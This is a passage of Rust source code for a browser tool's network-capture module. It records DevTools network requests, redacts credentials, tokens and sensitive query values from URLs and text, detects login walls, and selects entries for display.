use serde_json::Value;
use std::borrow::Cow;
use std::sync::Arc;

pub const MAX_NETWORK_ENTRIES_PER_SESSION: usize = 400;
pub const DEFAULT_SHAPE_MAX_DEPTH: usize = 6;
pub const DEFAULT_SHAPE_MAX_BYTES: usize = 2_048;
pub const DEFAULT_SHAPE_SAMPLE_STRING_LEN: usize = 80;
pub const MAX_NETWORK_BODY_BYTES: usize = 2 * 1024 * 1024;
pub const MAX_NETWORK_TOTAL_BUFFER_BYTES: usize = 16 * 1024 * 1024;

const MAX_URL_QUERY_VALUE_CHARS: usize = 128;
const MAX_SHAPE_KEY_CHARS: usize = 64;
const SHAPE_TRUNCATION_SENTINEL_RESERVE: usize = 48;
pub const MAX_CAPTURED_HEADER_NAMES: usize = 12;
const MAX_HEADER_TOKEN_CHARS: usize = 64;

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RequestHeaderHints {
    pub had_auth: bool,
    pub auth_header_names: Vec<String>,
    pub auth_scheme: Option<String>,
    pub custom_header_names: Vec<String>,
    pub content_type: Option<String>,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct NetworkEntry {
    pub seq: u64,
    pub request_id: Arc<str>,
    pub method: String,
    /// First write hop, already redacted. CDP reuses the request ID on redirects.
    pub redirected_write: Option<Box<str>>,
    /// Always stored post-redaction (`redact_url`) and single-line sanitized.
    pub url: String,
    pub resource_type: String,
    pub status: Option<u16>,
    pub mime_type: String,
    pub failed: bool,
    pub finished: bool,
    /// Always stored post-redaction (`redact_text`) and single-line sanitized.
    pub error_text: Option<String>,
    pub encoded_data_length: Option<u64>,
    pub request_had_auth: bool,
    /// Strictly validated lowercase auth header names (names only, zero values, <= 12 items).
    pub request_auth_header_names: Vec<String>,
    /// Strict public allowlist scheme parsed from `Authorization` prefix (never secret values).
    pub request_auth_scheme: Option<String>,
    /// Strictly validated lowercase non-auth `x-*` / `api-*` header names (names only, <= 12 items).
    pub request_custom_header_names: Vec<String>,
    /// Sanitized MIME essence from `Content-Type` header before `;`.
    pub request_content_type: Option<String>,
    /// Strict deduplicated allowlist of non-sensitive response metadata headers (<= 9 entries).
    pub safe_response_headers: Vec<(String, String)>,
}

impl NetworkEntry {
    pub fn handle(&self) -> String {
        format!("r{}", self.seq)
    }

    pub fn login_wall_hint(&self) -> Option<&'static str> {
        detect_login_wall(self.status, &self.mime_type, &self.resource_type, None)
    }

    pub fn is_write_method(&self) -> bool {
        !matches!(self.method.as_str(), "GET" | "HEAD" | "OPTIONS")
    }

    pub fn involves_write(&self) -> bool {
        self.is_write_method() || self.redirected_write.is_some()
    }

    pub fn remember_write_redirect(&mut self, status: Option<u16>) {
        if self.is_write_method() && self.redirected_write.is_none() {
            let code = status.map_or_else(|| "redirect".to_string(), |s| s.to_string());
            self.redirected_write = Some(
                format!("{} {} -> {code} -> ", self.method, truncate_url_for_summary(&self.url, 72))
                    .into_boxed_str(),
            );
        }
    }

    /// Priority tier for ring-buffer eviction (higher = kept longer):
    /// 2 = write methods, in-flight requests, or failed/4xx/5xx Fetch/XHR/Document;
    /// 1 = normal Fetch/XHR/Document GETs;
    /// 0 = static assets, scripts, images, fonts (including aborted/404 ones).
    pub fn eviction_priority(&self, is_inflight: bool) -> u8 {
        let api_or_doc = matches!(self.resource_type.as_str(), "Fetch" | "XHR" | "Document");
        if is_inflight
            || self.involves_write()
            || (api_or_doc && (self.failed || self.status.is_some_and(|s| s >= 400)))
        {
            2
        } else if api_or_doc {
            1
        } else {
            0
        }
    }

    /// Compact single-line receipt summary (safe post-redaction URL, bounded length).
    pub fn format_compact_trigger_summary(&self) -> String {
        let state = if self.failed {
            "FAILED".to_string()
        } else if let Some(code) = self.status {
            code.to_string()
        } else {
            "inflight".to_string()
        };
        let short_url = truncate_url_for_summary(&self.url, 72);
        format!(
            "{}{} {} -> {} [{}]",
            self.redirected_write.as_deref().unwrap_or(""),
            self.method,
            short_url,
            state,
            self.handle()
        )
    }
}

fn truncate_url_for_summary(url: &str, max_chars: usize) -> Cow<'_, str> {
    if url.chars().count() <= max_chars {
        return Cow::Borrowed(url);
    }
    let keep = max_chars.saturating_sub(3);
    let mut out = String::with_capacity(keep + 3);
    for ch in url.chars().take(keep) {
        out.push(ch);
    }
    out.push_str("...");
    Cow::Owned(out)
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ShapeOptions {
    pub max_depth: usize,
    pub max_bytes: usize,
    pub sample_string_len: usize,
}

impl Default for ShapeOptions {
    fn default() -> Self {
        Self {
            max_depth: DEFAULT_SHAPE_MAX_DEPTH,
            max_bytes: DEFAULT_SHAPE_MAX_BYTES,
            sample_string_len: DEFAULT_SHAPE_SAMPLE_STRING_LEN,
        }
    }
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct ShapeResult {
    pub entries: Vec<(String, String)>,
    pub truncated: bool,
    pub used_bytes: usize,
}

#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CliProjectionHint {
    pub root: Option<String>,
    pub pick: Vec<String>,
}

/// Zero-allocation ASCII case-insensitive substring check.
fn contains_ascii_ignore_case(haystack: &str, needle_lower_ascii: &[u8]) -> bool {
    let h = haystack.as_bytes();
    let n = needle_lower_ascii.len();
    if n == 0 || h.len() < n {
        return false;
    }
    h.windows(n)
        .any(|w| w.eq_ignore_ascii_case(needle_lower_ascii))
}

/// Zero-allocation ASCII case-insensitive prefix check on a byte slice.
fn starts_with_ascii_ignore_case(haystack: &str, prefix_ascii: &[u8]) -> bool {
    haystack
        .as_bytes()
        .get(..prefix_ascii.len())
        .is_some_and(|head| head.eq_ignore_ascii_case(prefix_ascii))
}

/// Single-line, UTF-8-safe truncation that replaces `\r`/`\n`/`\t` with spaces and never injects
/// multiline Markdown banners into list items or headers.
pub fn sanitize_inline(raw: &str, max_chars: usize) -> String {
    if max_chars == 0 {
        return String::new();
    }
    let mut out = String::with_capacity(raw.len().min(max_chars.saturating_add(4)));
    let mut truncated = false;
    for (count, ch) in raw.chars().enumerate() {
        if count >= max_chars {
            truncated = true;
            break;
        }
        let clean = match ch {
            '\r' | '\n' | '\t' => ' ',
            c if c.is_control() => ' ',
            c => c,
        };
        out.push(clean);
    }
    if truncated {
        out.push_str("...");
    }
    out
}

/// Zero-allocation variant of `sanitize_inline` for already-clean short identifiers on hot paths.
pub fn sanitize_inline_cow(raw: &str, max_chars: usize) -> Cow<'_, str> {
    if max_chars == 0 {
        return Cow::Borrowed("");
    }
    let is_clean = raw
        .chars()
        .enumerate()
        .all(|(idx, ch)| idx < max_chars && !matches!(ch, '\r' | '\n' | '\t') && !ch.is_control());
    if is_clean {
        Cow::Borrowed(raw)
    } else {
        Cow::Owned(sanitize_inline(raw, max_chars))
    }
}

/// Parse short request handle like `"r12"` or `"R12"` into its numeric sequence id without allocating.
pub fn parse_network_handle_seq(key: &str) -> Option<u64> {
    let trimmed = key.trim();
    let rest = trimmed
        .strip_prefix('r')
        .or_else(|| trimmed.strip_prefix('R'))?;
    if rest.is_empty() || !rest.bytes().all(|b| b.is_ascii_digit()) {
        return None;
    }
    rest.parse::<u64>().ok()
}

/// Skip expensive `Network.getResponseBody` CDP transfers for clearly binary media/font responses.
pub fn is_obviously_binary_mime(mime_type: &str) -> bool {
    let trimmed = mime_type.trim();
    starts_with_ascii_ignore_case(trimmed, b"image/")
        || starts_with_ascii_ignore_case(trimmed, b"video/")
        || starts_with_ascii_ignore_case(trimmed, b"audio/")
        || starts_with_ascii_ignore_case(trimmed, b"font/")
        || starts_with_ascii_ignore_case(trimmed, b"application/octet-stream")
        || starts_with_ascii_ignore_case(trimmed, b"application/pdf")
        || starts_with_ascii_ignore_case(trimmed, b"application/zip")
        || starts_with_ascii_ignore_case(trimmed, b"application/wasm")
}

/// Strict allowlist for response header values that are safe to surface as metadata.
/// Zero-alloc filtering on non-matching headers, deduplicated by lowercase header name (<= 9 items).
pub fn extract_safe_response_headers(
    headers_obj: &serde_json::Map<String, Value>,
) -> Vec<(String, String)> {
    const SAFE_HEADERS: &[&str] = &[
        "cache-control",
        "content-encoding",
        "content-length",
        "content-type",
        "location",
        "retry-after",
        "x-ratelimit-limit",
        "x-ratelimit-remaining",
        "x-ratelimit-reset",
    ];
    let mut out: Vec<(String, String)> = Vec::new();
    for (k, v) in headers_obj {
        let trimmed_k = k.trim();
        let Some(&canonical) = SAFE_HEADERS
            .iter()
            .find(|&&allowed| trimmed_k.eq_ignore_ascii_case(allowed))
        else {
            continue;
        };
        let Some(raw_val) = v.as_str() else {
            continue;
        };
        let sanitized = if canonical == "location" {
            redact_url(raw_val)
        } else {
            redact_text(raw_val, 160)
        };
        if let Some(existing) = out.iter_mut().find(|(ek, _)| ek == canonical) {
            existing.1 = sanitized;
        } else {
            out.push((canonical.to_string(), sanitized));
        }
    }
    out.sort_by(|a, b| a.0.cmp(&b.0));
    out
}

/// Detect whether any request header carries authentication / session material without allocating
/// or storing any header values.
#[cfg(test)]
pub fn headers_contain_auth(headers_obj: &serde_json::Map<String, Value>) -> bool {
    const AUTH_NEEDLES: &[&[u8]] = &[
        b"auth",
        b"cookie",
        b"token",
        b"csrf",
        b"xsrf",
        b"api-key",
        b"apikey",
        b"api_key",
        b"session",
        b"secret",
        b"signature",
    ];
    headers_obj.keys().any(|k| {
        let trimmed = k.trim();
        AUTH_NEEDLES
            .iter()
            .any(|needle| contains_ascii_ignore_case(trimmed, needle))
    })
}

fn is_safe_header_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= MAX_HEADER_TOKEN_CHARS
        && name
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_')
}

fn header_name_is_auth(lower_name: &str) -> bool {
    const AUTH_NEEDLES: &[&[u8]] = &[
        b"auth",
        b"cookie",
        b"token",
        b"csrf",
        b"xsrf",
        b"api-key",
        b"apikey",
        b"api_key",
        b"session",
        b"secret",
        b"signature",
    ];
    AUTH_NEEDLES
        .iter()
        .any(|needle| contains_ascii_ignore_case(lower_name, needle))
}

fn classify_auth_scheme(raw_value: &str) -> Option<&'static str> {
    let token = raw_value.split_whitespace().next().unwrap_or("");
    if token.is_empty() {
        return None;
    }
    if token.eq_ignore_ascii_case("bearer") {
        Some("Bearer")
    } else if token.eq_ignore_ascii_case("basic") {
        Some("Basic")
    } else if token.eq_ignore_ascii_case("digest") {
        Some("Digest")
    } else if token.eq_ignore_ascii_case("token") {
        Some("Token")
    } else if token.eq_ignore_ascii_case("apikey") || token.eq_ignore_ascii_case("api-key") {
        Some("APIKey")
    } else {
        Some("Custom")
    }
}

fn push_sorted_capped(target: &mut Vec<String>, item: String, cap: usize) {
    if item.is_empty() || target.len() >= cap && !target.iter().any(|x| x == &item) {
        return;
    }
    if !target.iter().any(|x| x == &item) {
        target.push(item);
        target.sort();
        if target.len() > cap {
            target.truncate(cap);
        }
    }
}

/// Extract strictly zero-secret request header hints (header names, public auth scheme prefix,
/// non-auth custom `x-*`/`api-*` header names, and sanitized `Content-Type` essence).
pub fn extract_request_header_hints(
    headers_obj: &serde_json::Map<String, Value>,
) -> RequestHeaderHints {
    let mut hints = RequestHeaderHints::default();
    for (k, v) in headers_obj {
        let trimmed_k = k.trim();
        if !is_safe_header_name(trimmed_k) {
            continue;
        }
        let lower_k = trimmed_k.to_ascii_lowercase();
        if header_name_is_auth(&lower_k) {
            hints.had_auth = true;
            push_sorted_capped(
                &mut hints.auth_header_names,
                lower_k.clone(),
                MAX_CAPTURED_HEADER_NAMES,
            );
            if lower_k == "authorization" && hints.auth_scheme.is_none() {
                if let Some(raw_val) = v.as_str() {
                    if let Some(scheme) = classify_auth_scheme(raw_val) {
                        hints.auth_scheme = Some(scheme.to_string());
                    }
                }
            }
        } else if (lower_k.starts_with("x-") || lower_k.starts_with("api-"))
            && !lower_k.starts_with("sec-")
        {
            push_sorted_capped(
                &mut hints.custom_header_names,
                lower_k,
                MAX_CAPTURED_HEADER_NAMES,
            );
        } else if lower_k == "content-type" && hints.content_type.is_none() {
            if let Some(raw_ct) = v.as_str() {
                let essence = raw_ct.split(';').next().unwrap_or("").trim();
                if !essence.is_empty() {
                    hints.content_type = Some(sanitize_inline(essence, MAX_HEADER_TOKEN_CHARS));
                }
            }
        }
    }
    hints
}

pub fn merge_hints_into(dst: &mut RequestHeaderHints, src: &RequestHeaderHints) {
    dst.had_auth |= src.had_auth;
    for name in &src.auth_header_names {
        push_sorted_capped(
            &mut dst.auth_header_names,
            name.clone(),
            MAX_CAPTURED_HEADER_NAMES,
        );
    }
    if dst.auth_scheme.is_none() {
        dst.auth_scheme = src.auth_scheme.clone();
    }
    for name in &src.custom_header_names {
        push_sorted_capped(
            &mut dst.custom_header_names,
            name.clone(),
            MAX_CAPTURED_HEADER_NAMES,
        );
    }
    if dst.content_type.is_none() {
        dst.content_type = src.content_type.clone();
    }
}

pub fn merge_request_header_hints(entry: &mut NetworkEntry, hints: &RequestHeaderHints) {
    entry.request_had_auth |= hints.had_auth;
    for name in &hints.auth_header_names {
        push_sorted_capped(
            &mut entry.request_auth_header_names,
            name.clone(),
            MAX_CAPTURED_HEADER_NAMES,
        );
    }
    if entry.request_auth_scheme.is_none() {
        entry.request_auth_scheme = hints.auth_scheme.clone();
    }
    for name in &hints.custom_header_names {
        push_sorted_capped(
            &mut entry.request_custom_header_names,
            name.clone(),
            MAX_CAPTURED_HEADER_NAMES,
        );
    }
    if entry.request_content_type.is_none() {
        entry.request_content_type = hints.content_type.clone();
    }
}

fn is_sensitive_query_key(key: &str) -> bool {
    let trimmed = key.trim();
    if trimmed.is_empty() {
        return false;
    }
    const EXACT_KEYS: &[&str] = &[
        "key",
        "sig",
        "sign",
        "sid",
        "skey",
        "code",
        "nonce",
        "pin",
        "pass_ticket",
        "awsaccesskeyid",
    ];
    if EXACT_KEYS
        .iter()
        .any(|exact| trimmed.eq_ignore_ascii_case(exact))
    {
        return true;
    }
    if trimmed.len() > 4 {
        let tail4 = &trimmed.as_bytes()[trimmed.len() - 4..];
        if tail4.eq_ignore_ascii_case(b"_key") || tail4.eq_ignore_ascii_case(b"-key") {
            return true;
        }
    }
    const SUBSTR_KEYS: &[&[u8]] = &[
        b"code_verifier",
        b"verifier",
        b"token",
        b"secret",
        b"password",
        b"passwd",
        b"pwd",
        b"auth",
        b"cookie",
        b"session",
        b"csrf",
        b"xsrf",
        b"jwt",
        b"cred",
        b"ticket",
        b"apikey",
        b"api_key",
        b"api-key",
        b"signature",
        b"oauth",
        b"bearer",
        b"otp",
        b"private_key",
    ];
    SUBSTR_KEYS
        .iter()
        .any(|needle| contains_ascii_ignore_case(trimmed, needle))
}

fn is_redirect_query_key(key: &str) -> bool {
    const REDIRECT_KEYS: &[&str] = &[
        "next",
        "redirect",
        "redirect_uri",
        "redirect_url",
        "return",
        "return_to",
        "return_url",
        "callback",
        "continue",
        "url",
        "target",
        "goto",
        "dest",
        "forward",
    ];
    let trimmed = key.trim();
    REDIRECT_KEYS
        .iter()
        .any(|k| trimmed.eq_ignore_ascii_case(k))
}

fn is_jwt_like(s: &str) -> bool {
    if s.len() < 30 || !s.starts_with("eyJ") {
        return false;
    }
    let mut parts = s.split('.');
    let (Some(p1), Some(p2), Some(p3), None) =
        (parts.next(), parts.next(), parts.next(), parts.next())
    else {
        return false;
    };
    p1.len() >= 10
        && p2.len() >= 10
        && p3.len() >= 8
        && [p1, p2, p3].iter().all(|p| {
            p.bytes()
                .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'='))
        })
}

const SECRET_PREFIXES: &[&str] = &[
    "sk-",
    "pk_live_",
    "sk_live_",
    "ghp_",
    "gho_",
    "ghu_",
    "ghs_",
    "github_pat_",
    "glpat-",
    "xoxb-",
    "xoxp-",
    "xoxs-",
    "AIza",
    "AKIA",
    "ASIA",
];

fn looks_like_secret_value(v: &str) -> bool {
    let trimmed = v.trim();
    if is_jwt_like(trimmed) {
        return true;
    }
    if starts_with_ascii_ignore_case(trimmed, b"bearer ")
        || starts_with_ascii_ignore_case(trimmed, b"bearer%20")
        || starts_with_ascii_ignore_case(trimmed, b"bearer+")
        || starts_with_ascii_ignore_case(trimmed, b"basic ")
        || starts_with_ascii_ignore_case(trimmed, b"basic%20")
        || starts_with_ascii_ignore_case(trimmed, b"basic+")
    {
        return true;
    }
    SECRET_PREFIXES
        .iter()
        .any(|p| trimmed.starts_with(p) && trimmed.len() >= p.len() + 6)
}

fn redact_url_inner(raw: &str, depth: usize) -> String {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    if starts_with_ascii_ignore_case(trimmed, b"data:") {
        let meta = trimmed
            .split_once(',')
            .map(|(head, _)| sanitize_inline(head, 48))
            .unwrap_or_else(|| "data:".to_string());
        return format!("{},[REDACTED]", meta);
    }
    if starts_with_ascii_ignore_case(trimmed, b"javascript:") {
        return "javascript:[REDACTED]".to_string();
    }

    let (before_frag, fragment_opt) = match trimmed.split_once('#') {
        Some((before, frag)) => (before, Some(frag)),
        None => (trimmed, None),
    };

    let (base_raw, query_opt) = match before_frag.split_once('?') {
        Some((b, q)) => (b, Some(q)),
        None => (before_frag, None),
    };

    // Strip userinfo (`scheme://user:pass@host/...` -> `scheme://[REDACTED]@host/...`)
    // and redact path segments that carry JWTs or known secret key prefixes.
    let mut out = String::with_capacity(trimmed.len().min(540));
    let path_start = if let Some(scheme_pos) = base_raw.find("://") {
        let after_scheme = &base_raw[scheme_pos + 3..];
        let auth_end = after_scheme.find('/').unwrap_or(after_scheme.len());
        let authority = &after_scheme[..auth_end];
        out.push_str(&base_raw[..scheme_pos + 3]);
        if let Some(at_pos) = authority.rfind('@') {
            out.push_str("[REDACTED]@");
            out.push_str(&authority[at_pos + 1..]);
        } else {
            out.push_str(authority);
        }
        scheme_pos + 3 + auth_end
    } else {
        0
    };

    let path_part = &base_raw[path_start..];
    if !path_part.is_empty() {
        for (idx, seg) in path_part.split('/').enumerate() {
            if idx > 0 {
                out.push('/');
            }
            if seg.is_empty() {
                continue;
            }
            // Path (matrix) parameters such as `home;jsessionid=8F3A...` carry URL-rewritten
            // session IDs; treat each `;k=v` like a query parameter.
            let mut parts = seg.split(';');
            let head = parts.next().unwrap_or("");
            if !head.is_empty() && looks_like_secret_value(head) {
                out.push_str("[REDACTED]");
            } else {
                out.push_str(head);
            }
            for param in parts {
                out.push(';');
                match param.split_once('=') {
                    Some((k, v)) if is_sensitive_query_key(k) || looks_like_secret_value(v) => {
                        out.push_str(k);
                        out.push_str("=[REDACTED]");
                    }
                    _ if looks_like_secret_value(param) => out.push_str("[REDACTED]"),
                    _ => out.push_str(param),
                }
            }
        }
    }

    if let Some(query) = query_opt {
        out.push('?');
        let mut first = true;
        for seg in query.split('&') {
            if !first {
                out.push('&');
            }
            first = false;
            if let Some((k, v)) = seg.split_once('=') {
                let has_encoded_url = contains_ascii_ignore_case(v, b"%3f")
                    || contains_ascii_ignore_case(v, b"%3d")
                    || contains_ascii_ignore_case(v, b"%23");
                let has_raw_nested = v.contains("://")
                    || (v.starts_with('/') && v.contains('?'))
                    || (is_redirect_query_key(k) && v.contains('?'));
                if is_sensitive_query_key(k) || looks_like_secret_value(v) {
                    out.push_str(k);
                    out.push_str("=[REDACTED]");
                } else if has_encoded_url {
                    // Percent-encoded nested URLs/queries are redacted fail-closed so hidden
                    // `%3Faccess_token%3D...` or `%23token%3D...` never leaks through.
                    out.push_str(k);
                    out.push_str("=[REDACTED_URL]");
                } else if has_raw_nested {
                    out.push_str(k);
                    out.push('=');
                    if depth < 2 {
                        out.push_str(&redact_url_inner(v, depth + 1));
                    } else {
                        out.push_str("[REDACTED_URL]");
                    }
                } else {
                    let char_len = v.chars().count();
                    if char_len > MAX_URL_QUERY_VALUE_CHARS {
                        out.push_str(k);
                        out.push_str(&format!("=[TRUNCATED len={}]", char_len));
                    } else {
                        out.push_str(seg);
                    }
                }
            } else if looks_like_secret_value(seg) || seg.chars().count() > 64 {
                out.push_str("[REDACTED]");
            } else {
                out.push_str(seg);
            }
        }
    }

    if let Some(frag) = fragment_opt {
        let sensitive_frag = frag.contains('=')
            || looks_like_secret_value(frag)
            || contains_ascii_ignore_case(frag, b"token")
            || contains_ascii_ignore_case(frag, b"secret")
            || contains_ascii_ignore_case(frag, b"auth")
            || contains_ascii_ignore_case(frag, b"code")
            || contains_ascii_ignore_case(frag, b"key")
            || contains_ascii_ignore_case(frag, b"session");
        out.push('#');
        if sensitive_frag {
            out.push_str("[REDACTED]");
        } else {
            out.push_str(&sanitize_inline(frag, 64));
        }
    }

    sanitize_inline(&out, 512)
}

/// Sanitize a URL so userinfo, path secrets, sensitive query params, nested redirect URLs,
/// JWTs, OAuth fragments, and data URIs never leak credentials into logs or MCP responses.
pub fn redact_url(raw: &str) -> String {
    redact_url_inner(raw, 0)
}

fn is_token_delim(b: u8) -> bool {
    b.is_ascii_whitespace() || matches!(b, b'"' | b'\'' | b',' | b';' | b')' | b']' | b'}' | b'&')
}

/// Consume a possibly quoted (or `\"` / `\'` escaped-quoted) secret token value and return the
/// index immediately following the token and its closing quote.
fn consume_redacted_token(bytes: &[u8], mut j: usize) -> usize {
    let (quote, escaped_quote) = if bytes.get(j..j + 2) == Some(b"\\\"") {
        j += 2;
        (Some(b'"'), true)
    } else if bytes.get(j..j + 2) == Some(b"\\'") {
        j += 2;
        (Some(b'\''), true)
    } else if j < bytes.len() && matches!(bytes[j], b'"' | b'\'') {
        let q = bytes[j];
        j += 1;
        (Some(q), false)
    } else {
        (None, false)
    };

    while j < bytes.len() {
        if escaped_quote {
            if let Some(q) = quote {
                if bytes.get(j) == Some(&b'\\') && bytes.get(j + 1) == Some(&q) {
                    j += 2;
                    break;
                }
            }
        }
        if is_token_delim(bytes[j]) {
            if !escaped_quote {
                if let Some(q) = quote {
                    if bytes[j] == q {
                        j += 1;
                    }
                }
            }
            break;
        }
        j += 1;
    }
    j
}

/// Redact Bearer/Basic tokens (including multi-space, quoted, & escaped-quote forms), JWTs, known
/// API secret prefixes, and inline `key=value` sensitive pairs in arbitrary diagnostic strings.
/// Uses zero-alloc byte prefix matching so multi-byte UTF-8 inputs stay strictly O(N).
pub fn redact_text(input: &str, max_chars: usize) -> String {
    let mut out = String::with_capacity(input.len().min(max_chars.saturating_add(32)));
    let bytes = input.as_bytes();
    let mut i = 0usize;
    while i < bytes.len() {
        let rest = &input[i..];

        // 1. Bearer / Basic auth headers (handles multiple spaces/tabs and quoted/escaped-quote tokens)
        let auth_scheme = if bytes.get(i..i + 7).is_some_and(|p| {
            p.eq_ignore_ascii_case(b"bearer ") || p.eq_ignore_ascii_case(b"bearer\t")
        }) {
            Some(("Bearer [REDACTED]", 7usize))
        } else if bytes.get(i..i + 6).is_some_and(|p| {
            p.eq_ignore_ascii_case(b"basic ") || p.eq_ignore_ascii_case(b"basic\t")
        }) {
            Some(("Basic [REDACTED]", 6usize))
        } else {
            None
        };
        if let Some((replacement, skip)) = auth_scheme {
            out.push_str(replacement);
            i += skip;
            while i < bytes.len() && matches!(bytes[i], b' ' | b'\t') {
                i += 1;
            }
            i = consume_redacted_token(bytes, i);
            continue;
        }

        // 2. 3-segment JWT (`eyJ...`)
        if rest.starts_with("eyJ") {
            let token_len = rest
                .bytes()
                .take_while(|b| b.is_ascii_alphanumeric() || matches!(b, b'-' | b'_' | b'.' | b'='))
                .count();
            if let Some(candidate) = rest.get(..token_len) {
                if is_jwt_like(candidate) {
                    out.push_str("[REDACTED_JWT]");
                    i += token_len;
                    continue;
                }
            }
        }

        // 3. Known API key / token prefixes (`sk-`, `ghp_`, `AKIA`, `AIza`, ...)
        if let Some(prefix) = SECRET_PREFIXES.iter().find(|p| rest.starts_with(**p)) {
            let tok_len = rest.bytes().take_while(|b| !is_token_delim(*b)).count();
            if tok_len >= prefix.len() + 6 {
                out.push_str("[REDACTED]");
                i += tok_len;
                continue;
            }
        }

        // 4. Inline `sensitive_key=value` / `sensitive_key: value` pairs (e.g. embedded URLs/logs)
        let prev_is_ident =
            i > 0 && (bytes[i - 1].is_ascii_alphanumeric() || matches!(bytes[i - 1], b'_' | b'-'));
        if !prev_is_ident && bytes[i].is_ascii_alphabetic() {
            const INLINE_KEYS: &[&[u8]] = &[
                b"code_verifier",
                b"access_token",
                b"refresh_token",
                b"api_key",
                b"apikey",
                b"api-key",
                b"session_id",
                b"password",
                b"passwd",
                b"secret",
                b"token",
                b"cookie",
            ];
            if let Some(matched_key) = INLINE_KEYS.iter().find(|k| {
                bytes
                    .get(i..i + k.len())
                    .is_some_and(|p| p.eq_ignore_ascii_case(k))
                    && bytes
                        .get(i + k.len())
                        .is_some_and(|b| matches!(b, b'=' | b':'))
            }) {
                let sep_pos = i + matched_key.len();
                let sep = bytes[sep_pos] as char;
                out.push_str(&input[i..sep_pos]);
                out.push(sep);
                let mut j = sep_pos + 1;
                while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                    out.push(bytes[j] as char);
                    j += 1;
                }
                j = consume_redacted_token(bytes, j);
                out.push_str("[REDACTED]");
                i = j;
                continue;
            }
        }

        if let Some(ch) = rest.chars().next() {
            out.push(ch);
            i += ch.len_utf8();
        } else {
            break;
        }
    }
    sanitize_inline(&out, max_chars)
}

/// Detect auth/WAF/rate-limit or HTML-instead-of-JSON login walls (zero-alloc on large bodies).
pub fn detect_login_wall(
    status: Option<u16>,
    mime_type: &str,
    resource_type: &str,
    body_opt: Option<&str>,
) -> Option<&'static str> {
    match status {
        Some(401) => return Some("AUTH_REQUIRED (HTTP 401)"),
        Some(403) => return Some("FORBIDDEN_OR_WAF (HTTP 403)"),
        Some(429) => return Some("RATE_LIMITED (HTTP 429)"),
        _ => {}
    }

    let is_api_resource =
        resource_type.eq_ignore_ascii_case("xhr") || resource_type.eq_ignore_ascii_case("fetch");
    let mime_is_html = contains_ascii_ignore_case(mime_type, b"text/html");
    let mime_is_json = contains_ascii_ignore_case(mime_type, b"json");
    let body_is_html = body_opt.is_some_and(|b| {
        let trimmed = b.trim_start();
        starts_with_ascii_ignore_case(trimmed, b"<!doctype html")
            || starts_with_ascii_ignore_case(trimmed, b"<html")
    });

    if is_api_resource && (mime_is_html || body_is_html) {
        return Some("LOGIN_WALL_HTML (HTML returned for XHR/Fetch API request)");
    }
    if mime_is_json && body_is_html {
        return Some("LOGIN_WALL_HTML (HTML body returned with JSON Content-Type)");
    }
    None
}

/// Filter out noisy static assets (images, fonts, CSS, media, sourcemaps) by default.
pub fn is_static_resource(resource_type: &str, redacted_url: &str) -> bool {
    const STATIC_TYPES: &[&str] = &[
        "image",
        "media",
        "font",
        "stylesheet",
        "manifest",
        "preflight",
        "ping",
        "cspviolationreport",
    ];
    if STATIC_TYPES
        .iter()
        .any(|t| resource_type.eq_ignore_ascii_case(t))
    {
        return true;
    }
    let without_query = redacted_url
        .split_once('?')
        .map_or(redacted_url, |(p, _)| p);
    let path_only = without_query
        .split_once('#')
        .map_or(without_query, |(p, _)| p);
    const STATIC_EXTS: &[&[u8]] = &[
        b".png", b".jpg", b".jpeg", b".gif", b".svg", b".webp", b".avif", b".ico", b".bmp",
        b".woff", b".woff2", b".ttf", b".otf", b".eot", b".css", b".map", b".mp4", b".webm",
        b".mp3", b".wav", b".ogg",
    ];
    let pb = path_only.as_bytes();
    STATIC_EXTS
        .iter()
        .any(|ext| pb.len() >= ext.len() && pb[pb.len() - ext.len()..].eq_ignore_ascii_case(ext))
}

fn is_background_script(e: &NetworkEntry) -> bool {
    e.resource_type.eq_ignore_ascii_case("script")
        && !e.failed
        && e.status.is_none_or(|c| c < 400)
        && !contains_ascii_ignore_case(&e.mime_type, b"json")
        && !contains_ascii_ignore_case(&e.mime_type, b"graphql")
}

fn is_api_priority_entry(e: &NetworkEntry) -> bool {
    e.resource_type.eq_ignore_ascii_case("fetch")
        || e.resource_type.eq_ignore_ascii_case("xhr")
        || e.resource_type.eq_ignore_ascii_case("eventsource")
        || e.resource_type.eq_ignore_ascii_case("websocket")
        || contains_ascii_ignore_case(&e.mime_type, b"json")
        || contains_ascii_ignore_case(&e.mime_type, b"graphql")
        || e.failed
        || e.status.is_some_and(|c| c >= 400)
        || e.login_wall_hint().is_some()
}

/// Select network entries for `browser_network`, hiding noisy non-failing JS bundles by default
/// and prioritizing `Fetch`/`XHR`/JSON/error entries when more than `max_entries` match.
pub fn select_network_entries_for_display<'a>(
    matched: &[&'a NetworkEntry],
    max_entries: usize,
    include_static: bool,
    has_filter: bool,
) -> (Vec<&'a NetworkEntry>, usize) {
    if max_entries == 0 || matched.is_empty() {
        return (Vec::new(), 0);
    }
    if include_static || has_filter {
        let start = matched.len().saturating_sub(max_entries);
        return (matched[start..].to_vec(), 0);
    }

    let mut primary: Vec<&'a NetworkEntry> = Vec::with_capacity(matched.len());
    let mut bg_scripts: Vec<&'a NetworkEntry> = Vec::new();
    for &entry in matched {
        if is_background_script(entry) {
            bg_scripts.push(entry);
        } else {
            primary.push(entry);
        }
    }

    if primary.is_empty() {
        let start = bg_scripts.len().saturating_sub(max_entries);
        return (bg_scripts[start..].to_vec(), 0);
    }

    let hidden_scripts = bg_scripts.len();
    if primary.len() <= max_entries {
        return (primary, hidden_scripts);
    }

    let mut priority: Vec<&'a NetworkEntry> = Vec::new();
    let mut secondary: Vec<&'a NetworkEntry> = Vec::new();
    for entry in primary {
        if is_api_priority_entry(entry) {
            priority.push(entry);
        } else {
            secondary.push(entry);
        }
    }

    let mut selected: Vec<&'a NetworkEntry> = Vec::with_capacity(max_entries);
    if priority.len() >= max_entries {
        let start = priority.len() - max_entries;
        selected.extend_from_slice(&priority[start..]);
    } else {
        let rem = max_entries - priority.len();
        let sec_start = secondary.len().saturating_sub(rem);
        selected.extend_from_slice(&secondary[sec_start..]);
        selected.extend_from_slice(&priority);
